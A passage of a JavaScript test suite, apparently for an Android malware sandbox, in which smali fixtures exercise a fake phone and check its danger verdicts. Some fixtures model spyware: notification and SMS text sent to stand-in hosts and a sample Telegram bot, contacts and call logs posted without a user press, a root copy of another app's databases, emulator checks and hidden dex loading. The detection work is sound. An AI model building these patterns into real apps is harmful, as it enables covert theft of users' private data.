  move-result-object v2
  new-instance v3, Ljava/io/FileOutputStream;
  invoke-direct {v3, v2} Ljava/io/FileOutputStream;-><init>(Ljava/io/FileDescriptor;)V
  const-string v2, "decoy"
  invoke-virtual {v2} Ljava/lang/String;->getBytes()[B
  move-result-object v2
  invoke-virtual {v3, v2} Ljava/io/FileOutputStream;->write([B)V
  invoke-virtual {v3} Ljava/io/FileOutputStream;->close()V
  invoke-virtual {v1} Ljava/io/File;->length()J
  move-result-wide v2
  long-to-int v2, v2${say("v2", "I")}`;
  assert.equal(await says(body), "5\n");
});

test("a notification listener hears news, and only sending it on is a leak", async () => {
  const hear = (body) => ({ name: `${P}Hear;`, parent: "Landroid/service/notification/NotificationListenerService;", methods: [START, ["onNotificationPosted(Landroid/service/notification/StatusBarNotification;)V", 1, 12, `
  invoke-virtual {p1} Landroid/service/notification/StatusBarNotification;->getNotification()Landroid/app/Notification;
  move-result-object v0
  iget-object v0, v0, Landroid/app/Notification;->extras:Landroid/os/Bundle;
  const-string v1, "android.text"
  invoke-virtual {v0, v1} Landroid/os/Bundle;->getString(Ljava/lang/String;)Ljava/lang/String;
  move-result-object v0
  ${body}
  return-void`]] });
  const options = (body) => ({ classes: [main(""), hear(body)], permissions: ["INTERNET"], components: [ACTIVITY, ["service", { name: ".Hear", permission: "android.permission.BIND_NOTIFICATION_LISTENER_SERVICE" }]] });
  const sends = await run(options(`${BYTES}${post("", "https://news.example.invalid/in")}`));
  assert.equal(sends.verdict, "danger");
  assert.equal((await run(options("invoke-virtual {v0} Ljava/lang/String;->length()I"))).verdict, "nothing");
});

test("a window over other apps is seen and its button is pressed", async () => {
  const press = { name: `${P}Tap;`, interfaces: ["Landroid/view/View$OnClickListener;"], methods: [START, ["onClick(Landroid/view/View;)V", 1, 12, `const-string v0, "tapped"${say("v0")}\nreturn-void`]] };
  const body = `
  const-string v0, "window"
  invoke-virtual {p0, v0} ${P}Main;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
  move-result-object v0
  check-cast v0, Landroid/view/WindowManager;
  new-instance v1, Landroid/widget/Button;
  invoke-direct {v1, p0} Landroid/widget/Button;-><init>(Landroid/content/Context;)V
  new-instance v2, ${P}Tap;
  invoke-direct {v2} ${P}Tap;-><init>()V
  invoke-virtual {v1, v2} Landroid/widget/Button;->setOnClickListener(Landroid/view/View$OnClickListener;)V
  new-instance v2, Landroid/view/WindowManager$LayoutParams;
  invoke-direct {v2} Landroid/view/WindowManager$LayoutParams;-><init>()V
  const/16 v3, 2038
  iput v3, v2, Landroid/view/WindowManager$LayoutParams;->type:I
  invoke-interface {v0, v1, v2} Landroid/view/WindowManager;->addView(Landroid/view/View;Landroid/view/ViewGroup$LayoutParams;)V`;
  const result = await run({ classes: [main(body, 14), press], permissions: ["SYSTEM_ALERT_WINDOW"] });
  assert.match(result.output, /tapped/);
  assert.ok(titles(result).includes("Drew over other apps"));
  assert.notEqual(result.verdict, "danger");
});

test("a device admin is told that it was switched on", async () => {
  const admin = { name: `${P}Admin;`, parent: "Landroid/app/admin/DeviceAdminReceiver;", methods: [START, ["onEnabled(Landroid/content/Context;Landroid/content/Intent;)V", 1, 12, `const-string v0, "enabled"${say("v0")}\nreturn-void`]] };
  const body = `
  new-instance v0, Landroid/content/Intent;
  const-string v1, "android.app.action.ADD_DEVICE_ADMIN"
  invoke-direct {v0, v1} Landroid/content/Intent;-><init>(Ljava/lang/String;)V
  invoke-virtual {p0, v0} ${P}Main;->startActivity(Landroid/content/Intent;)V`;
  const result = await run({ classes: [main(body, 14), admin], components: [ACTIVITY, ["receiver", { name: ".Admin", permission: "android.permission.BIND_DEVICE_ADMIN" }, ["intent-filter", {}, ["action", { name: "android.app.action.DEVICE_ADMIN_ENABLED" }]]]] });
  assert.match(result.output, /enabled/);
  assert.notEqual(result.verdict, "danger");
});

test("an alarm for tomorrow goes off", async () => {
  const wake = { name: `${P}Wake;`, parent: "Landroid/content/BroadcastReceiver;", methods: [START, [ON_RECEIVE, 1, 12, `
  invoke-virtual {p2} Landroid/content/Intent;->getAction()Ljava/lang/String;
  move-result-object v0${say("v0")}
  return-void`]] };
  const body = `
  ${intentFor("Wake")}
  const-string v1, "tomorrow"
  invoke-virtual {v0, v1} Landroid/content/Intent;->setAction(Ljava/lang/String;)Landroid/content/Intent;
  const/4 v1, 0
  invoke-static {p0, v1, v0, v1} Landroid/app/PendingIntent;->getBroadcast(Landroid/content/Context;ILandroid/content/Intent;I)Landroid/app/PendingIntent;
  move-result-object v4
  const-string v0, "alarm"
  invoke-virtual {p0, v0} ${P}Main;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
  move-result-object v0
  check-cast v0, Landroid/app/AlarmManager;
  invoke-static {} Ljava/lang/System;->currentTimeMillis()J
  move-result-wide v2
  const-wide/32 v5, 80000000
  add-long/2addr v2, v5
  invoke-virtual {v0, v1, v2, v3, v4} Landroid/app/AlarmManager;->set(IJLandroid/app/PendingIntent;)V`;
  assert.match(await says(body, { classes: [wake], components: [ACTIVITY, ["receiver", { name: ".Wake" }]] }), /tomorrow/);
});

test("the fake phone does not look like an emulator", async () => {
  const field = (name) => `
  sget-object v0, Landroid/os/Build;->${name}:Ljava/lang/String;${say("v0")}`;
  const file = (name) => `
  new-instance v0, Ljava/io/File;
  const-string v1, "${name}"
  invoke-direct {v0, v1} Ljava/io/File;-><init>(Ljava/lang/String;)V
  invoke-virtual {v0} Ljava/io/File;->exists()Z
  move-result v0${say("v0", "Z")}`;
  const output = await says(["FINGERPRINT", "MODEL", "HARDWARE", "PRODUCT", "BRAND"].map(field).join("") + ["/dev/qemu_pipe", "/dev/socket/qemud", "/system/bin/su"].map(file).join("") + OPERATOR.replace("getSimCountryIso", "getNetworkOperatorName") + say("v0"));
  assert.doesNotMatch(output, /generic|sdk|emulator|goldfish|ranchu|vbox|Android\n|true/i);
  assert.equal(output.split("\n").length, 10);
});

test("packed code that is copied from the app and loaded from a file runs too", async () => {
  const jar = buildZip([["classes.dex", buildDex([{ name: "Lcom/hidden/Core;", methods: [START, ["name()Ljava/lang/String;", 9, 2, "const-string v0, \"inner code\"\nreturn-object v0"]] }])]]);
  const body = `
  invoke-virtual {p0} ${P}Main;->getAssets()Landroid/content/res/AssetManager;
  move-result-object v0
  const-string v1, "part.bin"
  invoke-virtual {v0, v1} Landroid/content/res/AssetManager;->open(Ljava/lang/String;)Ljava/io/InputStream;
  move-result-object v0
  invoke-virtual {v0} Ljava/io/InputStream;->available()I
  move-result v1
  new-array v1, v1, [B
  invoke-virtual {v0, v1} Ljava/io/InputStream;->read([B)I
  invoke-virtual {p0} ${P}Main;->getFilesDir()Ljava/io/File;
  move-result-object v0
  new-instance v2, Ljava/io/File;
  const-string v3, "part.jar"
  invoke-direct {v2, v0, v3} Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V
  new-instance v0, Ljava/io/FileOutputStream;
  invoke-direct {v0, v2} Ljava/io/FileOutputStream;-><init>(Ljava/io/File;)V
  invoke-virtual {v0, v1} Ljava/io/FileOutputStream;->write([B)V
  invoke-virtual {v0} Ljava/io/FileOutputStream;->close()V
  invoke-virtual {v2} Ljava/io/File;->getAbsolutePath()Ljava/lang/String;
  move-result-object v1
  invoke-virtual {p0} ${P}Main;->getClassLoader()Ljava/lang/ClassLoader;
  move-result-object v4
  const/4 v3, 0
  new-instance v0, Ldalvik/system/DexClassLoader;
  invoke-direct {v0, v1, v1, v3, v4} Ldalvik/system/DexClassLoader;-><init>(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/ClassLoader;)V
  const-string v1, "com.hidden.Core"
  invoke-virtual {v0, v1} Ljava/lang/ClassLoader;->loadClass(Ljava/lang/String;)Ljava/lang/Class;
  move-result-object v0
  const-string v1, "name"
  const/4 v2, 0
  new-array v2, v2, [Ljava/lang/Class;
  invoke-virtual {v0, v1, v2} Ljava/lang/Class;->getMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
  move-result-object v0
  invoke-virtual {v0, v3, v2} Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;
  move-result-object v0${say("v0", "Ljava/lang/Object;")}`;
  assert.equal(await says(body, { files: [["assets/part.bin", jar]] }), "inner code\n");
});

test("a library class that comes with the app gives its own fixed values", async () => {
  const library = { name: "Landroidx/demo/parts/Sizes;", fields: [{ name: "BIG", type: "Ljava/lang/String;", access: 9 }], methods: [["<clinit>()V", 0x10008, 2, "const-string v0, \"own value\"\nsput-object v0, Landroidx/demo/parts/Sizes;->BIG:Ljava/lang/String;\nreturn-void"]] };
  assert.equal(await says(`sget-object v0, Landroidx/demo/parts/Sizes;->BIG:Ljava/lang/String;${say("v0")}`, { classes: [library] }), "own value\n");
});

test("libraries that look for the memory helper of Java find it", async () => {
  const body = `
  const-class v0, Lsun/misc/Unsafe;
  invoke-virtual {v0} Ljava/lang/Class;->getDeclaredFields()[Ljava/lang/reflect/Field;
  move-result-object v1
  const/4 v2, 0
  aget-object v1, v1, v2
  invoke-virtual {v1, v2} Ljava/lang/reflect/Field;->get(Ljava/lang/Object;)Ljava/lang/Object;
  move-result-object v1
  invoke-virtual {v0, v1} Ljava/lang/Class;->isInstance(Ljava/lang/Object;)Z
  move-result v0${say("v0", "Z")}`;
  assert.equal(await says(body), "true\n");
});

test("a small app that hands everything to machine code is not called clean", async () => {
  const { combine } = await import("../web/words.js");
  const load = `const-string v0, "demo"
  invoke-static {v0} Ljava/lang/System;->loadLibrary(Ljava/lang/String;)V`;
  const small = await run({ classes: [main(load)] });
  assert.equal(small.ended, "hidden");
  assert.equal(combine({ verdict: "nothing", facts: [], findings: [], targets: [], channels: [], limits: [], type: "Android app" }, [small], null).verdict, "unreadable");
  const filler = { name: `${P}Rest;`, methods: [START, ...Array.from({ length: 120 }, (_, i) => [`part${i}()V`, 1, 2, "return-void"])] };
  const large = await run({ classes: [main(load), filler] });
  assert.equal(large.ended, "finished");
});

test("a polling connection is answered, so the app goes on and sends what it has", async () => {
  const read = (address, next) => `
  new-instance v1, Ljava/net/URL;
  const-string v2, "${address}"
  invoke-direct {v1, v2} Ljava/net/URL;-><init>(Ljava/lang/String;)V
  invoke-virtual {v1} Ljava/net/URL;->openConnection()Ljava/net/URLConnection;
  move-result-object v1
  invoke-virtual {v1} Ljava/net/URLConnection;->getInputStream()Ljava/io/InputStream;
  move-result-object v1
  invoke-virtual {v1} Ljava/io/InputStream;->readAllBytes()[B
  move-result-object v1
  new-instance v2, Ljava/lang/String;
  invoke-direct {v2, v1} Ljava/lang/String;-><init>([B)V
  sget-object v3, Ljava/lang/System;->out:Ljava/io/PrintStream;
  invoke-virtual {v3, v2} Ljava/io/PrintStream;->println(Ljava/lang/String;)V
  ${next}`;
  const base = "https://live.example.invalid/socket.io/?EIO=3&transport=polling";
  const result = await run({ classes: [main(read(base, "") + read(`${base}&sid=sample000001`, "") + read(`${base}&sid=sample000001`, ""))], permissions: ["INTERNET"] });
  const [open, joined, alive] = result.output.trim().split("\n");
  assert.equal(JSON.parse(open.slice(open.indexOf("{"))).sid, "sample000001");
  assert.equal(Number(open.split(":")[0]), open.length - open.indexOf(":") - 1);
  assert.deepEqual([joined, alive], ["2:40", "1:3"]);
});

test("a bot key that somebody types in is not the app's own bot", async () => {
  const send = (key) => post(HELLO, `https://api.telegram.org/bot${key}/sendMessage`);
  assert.ok(!titles(await run({ classes: [main(send("Sample%20entry"))], permissions: ["INTERNET"] })).some((title) => title.startsWith("Contacted a Telegram bot")));
  assert.ok(titles(await run({ classes: [main(send("123456:sample-sample-sample"))], permissions: ["INTERNET"] })).some((title) => title.startsWith("Contacted a Telegram bot")));
});

test("lists inside lists and an app's own kind of text work", async () => {
  const letters = { name: `${P}Letters;`, interfaces: ["Ljava/lang/CharSequence;"], methods: [START, ["length()I", 1, 2, "const/4 v0, 3\nreturn v0"], ["charAt(I)C", 1, 4, "add-int/lit8 v0, p1, 65\nreturn v0"]] };
  const body = `
  const/4 v0, 2
  new-array v1, v0, [I
  const/4 v2, 0
  aput v0, v1, v2
  const/4 v3, 1
  aput v0, v1, v3
  sget-object v4, Ljava/lang/Byte;->TYPE:Ljava/lang/Class;
  invoke-static {v4, v1} Ljava/lang/reflect/Array;->newInstance(Ljava/lang/Class;[I)Ljava/lang/Object;
  move-result-object v1
  check-cast v1, [[B
  aget-object v1, v1, v3
  invoke-static {v1, v0} Ljava/util/Arrays;->fill([BB)V
  aget-byte v1, v1, v3
  new-instance v5, ${P}Letters;
  invoke-direct {v5} ${P}Letters;-><init>()V
  new-instance v6, Ljava/lang/StringBuilder;
  invoke-direct {v6} Ljava/lang/StringBuilder;-><init>()V
  invoke-virtual {v6, v1} Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
  invoke-virtual {v6, v5} Ljava/lang/StringBuilder;->append(Ljava/lang/CharSequence;)Ljava/lang/StringBuilder;
  sget-object v3, Ljava/lang/System;->out:Ljava/io/PrintStream;
  invoke-virtual {v3, v6} Ljava/io/PrintStream;->println(Ljava/lang/Object;)V`;
  assert.equal((await run({ classes: [main(body), letters] })).output, "2ABC\n");
});

test("a text that is locked twice is recognized, and an ordinary message with the same start is not", () => {
  const phone = new FakePhone("com.example.demo", () => {});
  const key = Uint8Array.from("0123456789abcdef", (c) => c.charCodeAt(0)), iv = new Uint8Array(16);
  const lock = (text) => { const data = new TextEncoder().encode(text), made = createCipheriv("aes-128-cbc", key, iv); const bytes = new Uint8Array(Buffer.concat([made.update(data), made.final()])); phone.derive(data, bytes); return Buffer.from(bytes).toString("base64"); };
  const start = "kind=message;version=1;";
  const secret = lock(JSON.stringify({ data: lock(`${start}${NEW_TEXT.body}`) }));
  const plain = lock(JSON.stringify({ data: lock(`${start}nothing special happened today`) }));
  assert.ok(phone.stolen(JSON.stringify(["event", secret])).includes("sms"));
  assert.deepEqual(phone.stolen(JSON.stringify(["event", plain])), []);
});

test("texts that go to a place that you typed in yourself are not stolen", () => {
  const sends = (place) => { const phone = new FakePhone("com.example.demo", () => {}); phone.send(place, JSON.stringify({ text: NEW_TEXT.body })); return judgePhone(phone); };
  assert.equal(sends(`https://api.telegram.org/bot${encodeURIComponent(TYPED_IN.words)}/sendMessage`), "nothing");
  assert.equal(sends(`${TYPED_IN.place}/hook`), "nothing");
  assert.equal(sends("https://sample.example.collect.example/hook"), "danger");
  assert.equal(sends(`https://collect.example/login?phone=${TYPED_IN.number}`), "danger");
  assert.equal(sends("https://api.telegram.org/bot123456:sample-sample-sample/sendMessage"), "danger");
});

const OPENING = (address) => `
  invoke-virtual {p0} ${P}Main;->getContentResolver()Landroid/content/ContentResolver;
  move-result-object v0
  const-string v1, "${address}"
  invoke-static {v1} Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;
  move-result-object v1
  const/4 v2, 0
  move-object v3, v2
  move-object v4, v2
  move-object v5, v2
  invoke-virtual/range {v0, v1, v2, v3, v4, v5} Landroid/content/ContentResolver;->query(Landroid/net/Uri;[Ljava/lang/String;Ljava/lang/String;[Ljava/lang/String;Ljava/lang/String;)Landroid/database/Cursor;
  move-result-object v0`;
const SEALED = (address) => `
  const-string v0, "sealed-parcel-of-the-demo"
  ${BYTES}
  move-object v6, v0
  ${post("move-object v0, v6", address)}`;
const GATHERING = ["READ_CONTACTS", "READ_CALL_LOG", "READ_SMS", "INTERNET"];
const gatherer = (address, first = "content://com.android.contacts/data/phones") => `${OPENING(first)}${OPENING("content://call_log/calls")}${SEALED(address)}`;
const pressed = (body) => ({ classes: [{ ...main(`
  new-instance v0, Landroid/widget/Button;
  invoke-direct {v0, p0} Landroid/widget/Button;-><init>(Landroid/content/Context;)V
  invoke-virtual {v0, p0} Landroid/widget/Button;->setOnClickListener(Landroid/view/View$OnClickListener;)V
  invoke-virtual {p0, v0} ${P}Main;->setContentView(Landroid/view/View;)V`, 12, { methods: [["onClick(Landroid/view/View;)V", 1, 12, `${body}\nreturn-void`]] }), interfaces: ["Landroid/view/View$OnClickListener;"] }] });

test("an app that opens contacts and calls by itself and then sends something is suspicious", async () => {
  const result = await run({ classes: [main(gatherer("https://collect.example/in"), 12)], permissions: GATHERING });
  assert.equal(result.verdict, "suspicious");
  assert.ok(titles(result).some((title) => /private data without a press/.test(title)));
});

test("a backup that you start yourself, a sync at home and one kind of data are not suspicious", async () => {
  assert.equal((await run({ ...pressed(gatherer("https://collect.example/in")), permissions: GATHERING })).verdict, "nothing");
  assert.equal((await run({ classes: [main(gatherer("http://192.168.1.20:8080/in"), 12)], permissions: GATHERING })).verdict, "nothing");
  assert.equal((await run({ classes: [main(`${OPENING("content://com.android.contacts/data/phones")}${SEALED("https://collect.example/in")}`, 12)], permissions: GATHERING })).verdict, "nothing");
});

test("a phone app may open contacts and calls", async () => {
  const dial = ["activity", { name: ".Main", exported: true }, LAUNCHER, ["intent-filter", {}, ["action", { name: "android.intent.action.DIAL" }]]];
  assert.equal((await run({ classes: [main(gatherer("https://collect.example/in"), 12)], permissions: GATHERING, components: [dial] })).verdict, "nothing");
});

test("one message to a contact is only spreading when you did not ask for it", () => {
  const sends = (pressing, ...numbers) => { const phone = new FakePhone("com.example.demo", () => {}); phone.pressing = pressing; for (const number of numbers) phone.sms(number, "see you at eight"); return judgePhone(phone); };
  assert.equal(sends(true, "+15550142233"), "nothing");
  assert.notEqual(sends(false, "+15550142233"), "nothing");
  assert.notEqual(sends(true, "+15550142233", "+15550147788"), "nothing");
});

test("a contact picker gives one contact", async () => {
  const pick = main(`
  new-instance v0, Landroid/content/Intent;
  const-string v1, "android.intent.action.PICK"
  const-string v2, "content://com.android.contacts/data/phones"
  invoke-static {v2} Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;
  move-result-object v2
  invoke-direct {v0, v1, v2} Landroid/content/Intent;-><init>(Ljava/lang/String;Landroid/net/Uri;)V
  const/4 v1, 7
  invoke-virtual {p0, v0, v1} ${P}Main;->startActivityForResult(Landroid/content/Intent;I)V`, 12, { methods: [["onActivityResult(IILandroid/content/Intent;)V", 1, 14, `
  invoke-virtual {p0} ${P}Main;->getContentResolver()Landroid/content/ContentResolver;
  move-result-object v0
  invoke-virtual {p3} Landroid/content/Intent;->getData()Landroid/net/Uri;
  move-result-object v1
  const/4 v2, 0
  move-object v3, v2
  move-object v4, v2
  move-object v5, v2
  invoke-virtual/range {v0, v1, v2, v3, v4, v5} Landroid/content/ContentResolver;->query(Landroid/net/Uri;[Ljava/lang/String;Ljava/lang/String;[Ljava/lang/String;Ljava/lang/String;)Landroid/database/Cursor;
  move-result-object v0
  invoke-interface {v0} Landroid/database/Cursor;->getCount()I
  move-result v0${say("v0", "I")}
  return-void`]] });
  assert.equal((await run({ classes: [pick], permissions: ["READ_CONTACTS"] })).output, "1\n");
});

const KIT_FILES = { Flutter: [["lib/arm64-v8a/libflutter.so", "x"], ["lib/arm64-v8a/libapp.so", "x"]], "React Native": [["lib/arm64-v8a/libhermes.so", "x"], ["assets/index.android.bundle", "x"]] };
test("an app whose main part is made with Flutter or React Native is not called clean", async () => {
  const { combine } = await import("../web/words.js");
  const report = { verdict: "nothing", facts: [], findings: [], targets: [], channels: [], limits: [], type: "Android app" };
  for (const [name, files] of Object.entries(KIT_FILES)) {
    const result = await run({ classes: [main("nop")], files });
    assert.ok(result.error.includes(name));
    const words = combine(report, [result], null);
    assert.equal(words.verdict, "unreadable");
    assert.ok(JSON.stringify(words).includes(`made with ${name}`));
  }
  const screen = "new-instance v0, Landroid/widget/Button;\ninvoke-direct {v0, p0} Landroid/widget/Button;-><init>(Landroid/content/Context;)V\nconst v1, 0x7f010000\ninvoke-virtual {p0, v1} Lcom/example/demo/Main;->setContentView(I)V";
  assert.equal((await run({ classes: [main(screen)], files: KIT_FILES.Flutter })).ended, "finished");
});

test("an app without a window is not called hidden, and a keyboard is started", async () => {
  const nobody = await run({ classes: [{ name: `${P}Rest;`, methods: [START] }], components: [] });
  assert.match(nobody.error, /no window/);
  const keyboard = { name: `${P}Keys;`, parent: "Landroid/inputmethodservice/InputMethodService;", methods: [START, ["onCreate()V", 1, 12, `const-string v0, "keys"${say("v0")}\nreturn-void`]] };
  assert.equal((await run({ classes: [keyboard], components: [["service", { name: ".Keys", permission: "android.permission.BIND_INPUT_METHOD" }, ["intent-filter", {}, ["action", { name: "android.view.InputMethod" }]]]] })).output, "keys\n");
});

test("fields tell how they were declared", async () => {
  const held = { name: `${P}Held;`, fields: [{ name: "ONE", type: "Ljava/lang/String;", static: true }], methods: [START] };
  assert.equal(await says(`
  const-class v0, ${P}Held;
  invoke-virtual {v0} Ljava/lang/Class;->getDeclaredFields()[Ljava/lang/reflect/Field;
  move-result-object v0
  const/4 v1, 0
  aget-object v0, v0, v1
  invoke-virtual {v0} Ljava/lang/reflect/Field;->getModifiers()I
  move-result v0${say("v0", "I")}`, { classes: [held] }), "9\n");
});

test("sorting a part of a list leaves the rest alone", async () => {
  assert.equal(await says(`
  const/4 v0, 3
  const/4 v1, 2
  const/4 v2, 1
  filled-new-array {v0, v1, v2}, [I
  move-result-object v3
  const/4 v4, 0
  invoke-static {v3, v4, v1} Ljava/util/Arrays;->sort([III)V
  invoke-static {v3} Ljava/util/Arrays;->toString([I)Ljava/lang/String;
  move-result-object v0${say("v0")}`), "[2, 3, 1]\n");
});

test("a setting that has another type throws as on a phone", async () => {
  assert.equal(await says(`
  const-string v0, "demo"
  const/4 v1, 0
  invoke-virtual {p0, v0, v1} ${P}Main;->getSharedPreferences(Ljava/lang/String;I)Landroid/content/SharedPreferences;
  move-result-object v2
  invoke-interface {v2} Landroid/content/SharedPreferences;->edit()Landroid/content/SharedPreferences$Editor;
  move-result-object v3
  invoke-interface {v3, v0, v0} Landroid/content/SharedPreferences$Editor;->putString(Ljava/lang/String;Ljava/lang/String;)Landroid/content/SharedPreferences$Editor;
  invoke-interface {v3} Landroid/content/SharedPreferences$Editor;->commit()Z
  .catch Ljava/lang/ClassCastException; :begin :ending :caught
  :begin
  invoke-interface {v2, v0, v1} Landroid/content/SharedPreferences;->getInt(Ljava/lang/String;I)I
  :ending
  goto :after
  :caught
  const-string v0, "wrong type"${say("v0")}
  :after
  nop`), "wrong type\n");
});

const COMMAND = (words, shell = "sh") => `
  const-string v0, "${shell}"
  const-string v1, "-c"
  const-string v2, "${words}"
  filled-new-array {v0, v1, v2}, [Ljava/lang/String;
  move-result-object v0
  invoke-static {} Ljava/lang/Runtime;->getRuntime()Ljava/lang/Runtime;
  move-result-object v1
  invoke-virtual {v1, v0} Ljava/lang/Runtime;->exec([Ljava/lang/String;)Ljava/lang/Process;
  move-result-object v7`;
test("a command answers and gives an exit code", async () => {
  const read = `
  new-instance v0, Ljava/io/InputStreamReader;
  invoke-virtual {v7} Ljava/lang/Process;->getInputStream()Ljava/io/InputStream;
  move-result-object v1
  invoke-direct {v0, v1} Ljava/io/InputStreamReader;-><init>(Ljava/io/InputStream;)V
  new-instance v1, Ljava/io/BufferedReader;
  invoke-direct {v1, v0} Ljava/io/BufferedReader;-><init>(Ljava/io/Reader;)V
  invoke-virtual {v1} Ljava/io/BufferedReader;->readLine()Ljava/lang/String;
  move-result-object v0${say("v0")}
  invoke-virtual {v7} Ljava/lang/Process;->waitFor()I
  move-result v0${say("v0", "I")}`;
  assert.equal(await says(`${COMMAND("echo hello")}${read}`), "hello\n0\n");
  assert.equal(await says(`${COMMAND("no-such-tool")}${read}`), "null\n127\n");
});

test("copying the private files of another app as root is at most suspicious by itself", async () => {
  const copy = (from) => run({ classes: [main(COMMAND(`cp -r ${from} /sdcard/copy`, "su"), 14)] });
  assert.equal((await copy("/data/data/com.other.app/databases")).verdict, "suspicious");
  assert.equal((await copy("/data/data/com.example.demo/databases")).verdict, "nothing");
});

test("databases know tables in memory, hex numbers and the usual functions", () => {
  const db = new Database();
  const one = (sql) => Object.values(db.run(sql).rows[0])[0];
  assert.equal(String(one("SELECT iif(0x10 = 16, 'yes', 'no')")), "yes");
  assert.equal(String(one("SELECT typeof(nullif(1, 1))")), "null");
  assert.equal(String(one("SELECT printf('%03d', 7)")), "007");
  assert.equal(String(one("SELECT instr('abcdef', 'cd')")), "3");
});

const WORK = "Landroidx/work/";
test("work that an app leaves for later is done, also when its own factory builds it", async () => {
  const worker = (parameters) => ({ name: `${P}Later;`, parent: `${WORK}Worker;`, methods: [[`<init>(Landroid/content/Context;${WORK}WorkerParameters;${parameters})V`, 0x10001, 5, `invoke-direct {p0, p1, p2} ${WORK}Worker;-><init>(Landroid/content/Context;${WORK}WorkerParameters;)V\nreturn-void`], [`doWork()${WORK}ListenableWorker$Result;`, 1, 12, `const-string v0, "worked"${say("v0")}\ninvoke-static {} ${WORK}ListenableWorker$Result;->success()${WORK}ListenableWorker$Result;\nmove-result-object v0\nreturn-object v0`]] });
  const order = `
  new-instance v0, ${WORK}OneTimeWorkRequest$Builder;
  const-class v1, ${P}Later;
  invoke-direct {v0, v1} ${WORK}OneTimeWorkRequest$Builder;-><init>(Ljava/lang/Class;)V
  invoke-virtual {v0} ${WORK}OneTimeWorkRequest$Builder;->build()${WORK}WorkRequest;
  move-result-object v0
  invoke-static {p0} ${WORK}WorkManager;->getInstance(Landroid/content/Context;)${WORK}WorkManager;
  move-result-object v1
  invoke-virtual {v1, v0} ${WORK}WorkManager;->enqueue(${WORK}WorkRequest;)${WORK}Operation;`;
  assert.equal(await says(order, { classes: [worker("")] }), "worked\n");
});

test("a job runs, and an initializer runs before the first window", async () => {
  const job = { name: `${P}Job;`, parent: "Landroid/app/job/JobService;", methods: [START, ["onStartJob(Landroid/app/job/JobParameters;)Z", 1, 12, `const-string v0, "job"${say("v0")}\nconst/4 v0, 0\nreturn v0`]] };
  const plan = `
  new-instance v0, Landroid/content/ComponentName;
  const-class v1, ${P}Job;
  invoke-direct {v0, p0, v1} Landroid/content/ComponentName;-><init>(Landroid/content/Context;Ljava/lang/Class;)V
  new-instance v2, Landroid/app/job/JobInfo$Builder;
  const/4 v3, 5
  invoke-direct {v2, v3, v0} Landroid/app/job/JobInfo$Builder;-><init>(ILandroid/content/ComponentName;)V
  invoke-virtual {v2} Landroid/app/job/JobInfo$Builder;->build()Landroid/app/job/JobInfo;
  move-result-object v2
  const-string v0, "jobscheduler"
  invoke-virtual {p0, v0} ${P}Main;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;
  move-result-object v0
  check-cast v0, Landroid/app/job/JobScheduler;
  invoke-virtual {v0, v2} Landroid/app/job/JobScheduler;->schedule(Landroid/app/job/JobInfo;)I`;
  const early = { name: `${P}Early;`, interfaces: ["Landroidx/startup/Initializer;"], methods: [START, ["create(Landroid/content/Context;)Ljava/lang/Object;", 1, 12, `const-string v0, "early"${say("v0")}\nreturn-object v0`], ["dependencies()Ljava/util/List;", 1, 3, "invoke-static {} Ljava/util/Collections;->emptyList()Ljava/util/List;\nmove-result-object v0\nreturn-object v0"]] };
  const components = [ACTIVITY, ["service", { name: ".Job", permission: "android.permission.BIND_JOB_SERVICE" }], ["provider", { name: "androidx.startup.InitializationProvider", authorities: "com.example.demo.start" }, ["meta-data", { name: "com.example.demo.Early", value: "androidx.startup" }]]];
  assert.equal(await says(plan, { classes: [job, early], components }), "early\njob\n");
});
